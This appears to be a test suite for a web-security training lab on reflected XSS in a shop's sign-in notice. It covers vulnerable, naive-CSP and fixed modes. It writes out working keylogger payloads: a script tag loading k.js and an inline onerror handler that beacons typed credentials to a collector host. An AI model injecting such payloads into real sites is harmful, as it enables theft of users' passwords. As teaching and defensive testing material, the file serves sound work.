import { beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, clearCollector, collectorLog, cookiePair, demoFences, getPage, postForm, presenterApi, readTrace } from "./helpers.ts";

const variant = "xss-keylogger";
const base = (mode: string) => `${ORIGINS.shop}/v/${variant}/${mode}`;
const collector = new URL(ORIGINS.collector).host;
/** The fixed shop's own notice, by code (msg=expired). */
const EXPIRED = "Your session has expired. Please sign in again.";
/** The attacker's link's notice: short, so the bot path stays readable. */
const NOTICE = "Please sign in.";
const SCRIPT = `<script src=//${collector}/k.js></script>`;
// On `document`: a key pressed in a field and the form's submit both bubble up to it.
// The keys go in the path of one /oob/naive/ request (Tab and Enter as "/"), so they show on loot/oob.
const INLINE = `<img src=x onerror="let b='';document.onkeydown=e=>{b=b.concat(e.key.length>1?'/':e.key)};document.onsubmit=()=>navigator.sendBeacon('//${collector}/oob/naive/'.concat(b))">`;
const VULN_LINK = `login?msg=${NOTICE}${SCRIPT}`;
const INLINE_LINK = `login?msg=${NOTICE}${INLINE}`;
/** A victim-bot path is one word: its spaces are written %20 (the server decodes them as the browser's link would). */
const asBotPath = (link: string) => link.replaceAll(" ", "%20");
/** The lesson's victim-bot fences, in order: the script link (Vulnerable), the same on Naive, the inline link (Naive). */
const BOT = { script: 0, scriptOnNaive: 1, inline: 2 } as const;
/** k.js's callback: the keys in the path, on the mode's /oob/ page. */
const KEYS = (mode: string) => new RegExp(`POST /oob/${mode}/erik\\.lund/lingonberry-2021/? from=`);
const lootPage = (mode: string) => getPage(`${ORIGINS.collector}/loot/oob/${mode}`);

beforeEach(clearCollector);

/** Has the bot (Erik) follow the n-th victim-bot fence's link on `mode` and sign in, typing. */
async function erikFollows(mode: string, index: number): Promise<void> {
  const r = await presenterApi("/api/victim/run", { variant, mode, step: 2, index });
  assert.equal(r.status, 200, r.text);
  const result = JSON.parse(r.text) as { ok: boolean; log: string[] };
  assert.equal(result.ok, true, r.text);
  assert.ok(result.log.includes(`signed in → /v/${variant}/${mode}/account`), r.text);
}
const waitFor = async (re: RegExp, ms = 5000): Promise<RegExpMatchArray> => {
  const deadline = Date.now() + ms;
  for (;;) {
    const m = (await collectorLog()).match(re);
    if (m) return m;
    if (Date.now() > deadline) throw new Error(`the collector never logged ${re}:\n${await collectorLog()}`);
    await new Promise((r) => setTimeout(r, 250));
  }
};

test("the lesson's links are the payloads the tests use", async () => {
  assert.deepEqual(await demoFences("A03/xss/keylogger.md", "victim-link"), [VULN_LINK, "login", VULN_LINK, "login?msg=expired"]);
  assert.deepEqual(await demoFences("A03/xss/keylogger.md", "victim-bot"), [
    `erik-follows-link ${asBotPath(VULN_LINK)}`,
    `erik-follows-link ${asBotPath(VULN_LINK)}`,
    `erik-follows-link ${asBotPath(INLINE_LINK)}`,
  ]);
  // The attacker signs in as Erik in the Victim pane with what the keylogger recorded.
  assert.deepEqual(await demoFences("A03/xss/keylogger.md", "victim"), ["erik.lund", "lingonberry-2021"]); // secret-scan:allow
  // No terminal step: the keys land on the collector's Callbacks page in the Victim pane.
  assert.deepEqual(await demoFences("A03/xss/keylogger.md"), []);
  assert.deepEqual(await demoFences("A03/xss/keylogger.md", "attacker-web"), ["loot/oob", "loot/oob"]);
  for (const link of [VULN_LINK, INLINE_LINK]) assert.doesNotMatch(link.split("?msg=")[1]!, /[+&#]/, "the query parser keeps the payload whole");
});

test("vulnerable: the notice comes back raw", async () => {
  const r = await getPage(`${base("vulnerable")}/${VULN_LINK}`);
  assert.equal(r.status, 200);
  assert.ok(r.text.includes(`<p class="notice" role="status">${NOTICE}${SCRIPT}</p>`), r.text);
  const plain = await getPage(`${base("vulnerable")}/login`);
  assert.doesNotMatch(plain.text, /class="notice"/, "no msg, no notice");
  const event = await readTrace(variant, (e) => e["kind"] === "note" && e["mode"] === "vulnerable" && String(e["detail"]) === `sign-in notice: ${NOTICE}${SCRIPT}`);
  assert.ok(event);
});

test("vulnerable: Erik's keystrokes reach the collector, and they sign the attacker in", { timeout: 90_000 }, async () => {
  await erikFollows("vulnerable", BOT.script);
  await waitFor(KEYS("vulnerable"));
  assert.match(await collectorLog(), /GET \/k\.js/);
  const loot = await lootPage("vulnerable");
  assert.match(loot.text, /<td>\/oob\/vulnerable\/erik\.lund\/lingonberry-2021<\/td>/);
  // The lesson's two victim fences: the captured username and password, typed into the plain sign-in page.
  const [customer, secret] = await demoFences("A03/xss/keylogger.md", "victim");
  assert.match((await getPage(`${base("vulnerable")}/login`)).text, /name="customer"[\s\S]*name="secret"/);
  const signIn = await postForm(`${base("vulnerable")}/login`, { customer: customer!, secret: secret! });
  assert.equal(signIn.status, 303, signIn.text);
  assert.equal(signIn.location, "account");
  assert.match((await getPage(`${base("vulnerable")}/account`, cookiePair(signIn))).text, /Welcome back, erik\.lund/);
  const visit = await readTrace(variant, (e) => e["kind"] === "browser" && /^erik\.lund's browser: GET http:\/\/127\.0\.0\.1:\d+\/v\/xss-keylogger\/vulnerable\/login\?msg=/.test(String(e["detail"])));
  assert.equal(visit["service"], "victim");
});

test("naive: the CSP blocks the external keylogger", { timeout: 60_000 }, async () => {
  const res = await fetch(`${base("naive")}/${VULN_LINK}`);
  assert.equal(res.headers.get("content-security-policy"), `script-src 'self' 'unsafe-inline'; frame-ancestors ${ORIGINS.presenter}`);
  assert.ok((await res.text()).includes(`${NOTICE}${SCRIPT}</p>`), "the notice is still raw: only the CSP stops the script");
  await erikFollows("naive", BOT.scriptOnNaive);
  await new Promise((r) => setTimeout(r, 3000));
  assert.doesNotMatch(await collectorLog(), /k\.js|\/oob\/naive\//, "the script never loaded, so nothing was sent");
  const blocked = await readTrace(variant, (e) => e["kind"] === "note" && e["mode"] === "naive" && /^blocked by CSP: .*the script 'http:\/\/127\.0\.0\.1:\d+\/k\.js' violates .*script-src 'self' 'unsafe-inline'/.test(String(e["detail"])));
  assert.equal(blocked["service"], "victim");
});

test("naive: an inline keylogger runs under 'unsafe-inline'", { timeout: 60_000 }, async () => {
  const r = await getPage(`${base("naive")}/${INLINE_LINK}`);
  assert.ok(r.text.includes(`${NOTICE}${INLINE}</p>`), "the handler comes back raw");
  await erikFollows("naive", BOT.inline);
  await waitFor(KEYS("naive"));
  assert.doesNotMatch(await collectorLog(), /k\.js/);
  assert.match((await lootPage("naive")).text, /<td>\/oob\/naive\/erik\.lund\/lingonberry-2021\/?<\/td>/);
});

test("fixed: free text is never shown, msg=expired is, and nothing reaches the collector", { timeout: 90_000 }, async () => {
  for (const link of [VULN_LINK, INLINE_LINK, "login?msg=constructor", "login?msg=__proto__"]) {
    const r = await getPage(`${base("fixed")}/${link}`);
    assert.equal(r.status, 200, link);
    assert.doesNotMatch(r.text, /class="notice"/, link);
    assert.ok(!r.text.includes("k.js") && !r.text.includes("onerror"), link);
  }
  const expired = await getPage(`${base("fixed")}/login?msg=expired`);
  assert.ok(expired.text.includes(`<p class="notice" role="status">${EXPIRED}</p>`), expired.text);
  const res = await fetch(`${base("fixed")}/login?msg=expired`);
  assert.match(res.headers.get("content-security-policy") ?? "", /script-src 'self';/);
  await res.text();
  await erikFollows("fixed", BOT.script);
  await erikFollows("fixed", BOT.inline);
  await new Promise((r) => setTimeout(r, 3000));
  assert.doesNotMatch(await collectorLog(), /k\.js|\/oob\/fixed\//);
});
